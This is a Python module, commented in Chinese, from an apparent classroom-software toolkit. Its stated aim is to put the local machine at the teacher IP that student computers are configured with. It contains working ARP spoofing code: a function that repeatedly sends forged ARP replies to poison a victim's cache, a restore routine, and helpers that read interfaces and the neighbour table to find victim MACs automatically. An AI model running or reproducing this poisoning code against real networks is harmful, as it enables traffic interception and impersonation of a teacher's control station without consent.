# -*- coding: utf-8 -*-
"""ARP 层：把本机放到学生配置的教师 IP 上，以及 netns 实验入口。"""
from __future__ import annotations

import os
import socket
import struct
import time

from oseasy_toolkit.features.discovery import arp_lab


def mac_bytes(mac):
    return bytes.fromhex(mac.replace(":", "").replace("-", ""))


def build_arp(eth_dst, eth_src, sha, spa, tha, tpa):
    eth = eth_dst + eth_src + bytearray([8, 6])
    arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2)
    arp += sha + socket.inet_aton(spa) + tha + socket.inet_aton(tpa)
    return eth + arp


def send_l2(iface, frame):
    if not hasattr(socket, "AF_PACKET"):
        raise RuntimeError("ARP 原始帧仅支持 Linux（AF_PACKET）")
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    try:
        sock.bind((iface, 0))
        sock.send(frame)
    finally:
        sock.close()


def iface_mac(iface):
    path = "/sys/class/net/%s/address" % iface
    try:
        return open(path).read().strip().upper()
    except OSError:
        raise RuntimeError("无法读取 %s 的 MAC（需要 Linux sysfs）" % iface)


def poison(iface, victim_ip, victim_mac, spoof_ip, attacker_mac=None,
           interval=None, count=0, dry_run=False, on_log=None):
    """周期性告诉 victim：spoof_ip 在本机 MAC 上。count=0 表示直到 Ctrl-C。"""
    log = on_log or (lambda text, tag="info": None)
    if interval is None:
        try:
            from oseasy_toolkit.features.preferences import timing
            interval = timing.get("arp.send_s")
        except Exception:            # noqa: BLE001
            interval = 2.0
    if attacker_mac is None:
        attacker_mac = iface_mac(iface)
    frame = build_arp(mac_bytes(victim_mac), mac_bytes(attacker_mac),
                      mac_bytes(attacker_mac), spoof_ip,
                      mac_bytes(victim_mac), victim_ip)
    log("poison: %s <- %s is-at %s" % (victim_ip, spoof_ip, attacker_mac), "warn")
    if dry_run:
        return frame
    if hasattr(os, "geteuid") and os.geteuid() != 0:
        raise RuntimeError("ARP 投毒需要 root")
    sent = 0
    while True:
        send_l2(iface, frame)
        sent += 1
        if count and sent >= count:
            break
        time.sleep(interval)
    return sent


def restore(iface, victim_ip, victim_mac, spoof_ip, real_mac,
            attacker_mac=None, count=3, on_log=None):
    """恢复正确映射。"""
    log = on_log or (lambda text, tag="info": None)
    if attacker_mac is None:
        attacker_mac = iface_mac(iface)
    frame = build_arp(mac_bytes(victim_mac), mac_bytes(attacker_mac),
                      mac_bytes(real_mac), spoof_ip,
                      mac_bytes(victim_mac), victim_ip)
    for _ in range(count):
        send_l2(iface, frame)
        time.sleep(0.5)
    log("restore: %s is-at %s" % (spoof_ip, real_mac), "done")
    return count


def run_lab(out_path="/tmp/arp_lab.json", keep=False):
    return arp_lab.run(out_path=out_path, keep=keep)
# ---------------------------------------------------------------- 环境与邻居
#
# 界面要「不让用户自己填 MAC」，就得先把这些事实读出来：
# 网卡列表（/sys/class/net）、默认路由接口（/proc/net/route）、邻居表（/proc/net/arp）。
# 全是 Linux 的只读文件；非 Linux 上返回空并给出原因，界面据此把按钮置灰。

SYS_NET = "/sys/class/net"


def available():
    """ARP 原始帧的前置条件：Linux AF_PACKET + root。返回 (ok, 说明)。"""
    if not hasattr(socket, "AF_PACKET"):
        return False, "当前系统没有 AF_PACKET —— ARP 原始帧仅 Linux 可用"
    if hasattr(os, "geteuid") and os.geteuid() != 0:
        return False, "需要 root 权限（原始二层帧）"
    return True, "Linux + root，可以发二层帧"


def list_ifaces():
    """枚举网卡 [(name, mac)]（排除 lo，按名字排序）。读不到返回 []。"""
    try:
        names = sorted(os.listdir(SYS_NET))
    except OSError:
        return []
    out = []
    for name in names:
        if name == "lo":
            continue
        try:
            with open(os.path.join(SYS_NET, name, "address")) as fh:
                mac = fh.read().strip().upper()
        except OSError:
            continue
        if mac:
            out.append((name, mac))
    return out


def parse_proc_net_route(text):
    """解析 /proc/net/route，返回默认路由的接口名；取不到返回 ""。"""
    for line in (text or "").splitlines()[1:]:
        parts = line.split()
        if len(parts) < 4:
            continue
        if parts[1] != "00000000":          # Destination 全零 = 默认路由
            continue
        try:
            if int(parts[3], 16) & 0x1:     # RTF_UP
                return parts[0]
        except ValueError:
            continue
    return ""


def default_iface():
    """默认路由接口名（猜一个"该用哪块网卡"的默认值）。"""
    try:
        with open("/proc/net/route") as fh:
            return parse_proc_net_route(fh.read())
    except OSError:
        return ""


def parse_proc_net_arp(text):
    """解析 /proc/net/arp（邻居表）。

    只保留**已完成**的条目：Flags 含 0x2（ATF_COM）且 MAC 不是全零 ——
    否则会给出一个 00:00:00:00:00:00 的"受害机 MAC"，投毒直接发不出去。
    返回 [{"ip", "mac", "iface"}]。
    """
    out = []
    for line in (text or "").splitlines()[1:]:
        parts = line.split()
        if len(parts) < 6:
            continue
        ip, _hwtype, flags, mac, _mask, iface = parts[:6]
        try:
            if not (int(flags, 16) & 0x2):
                continue
        except ValueError:
            continue
        mac = mac.upper()
        if mac in ("", "00:00:00:00:00:00"):
            continue
        out.append({"ip": ip, "mac": mac, "iface": iface})
    return out


def neighbors(iface=None):
    """当前邻居表条目；iface 非空时只保留该接口。"""
    try:
        with open("/proc/net/arp") as fh:
            rows = parse_proc_net_arp(fh.read())
    except OSError:
        return []
    if iface:
        rows = [r for r in rows if r["iface"] == iface]
    return rows


def mac_of(ip, iface=None):
    """按 IP 在邻居表里查 MAC；查不到返回 ""。"""
    ip = (ip or "").strip()
    for row in neighbors(iface):
        if row["ip"] == ip:
            return row["mac"]
    return ""
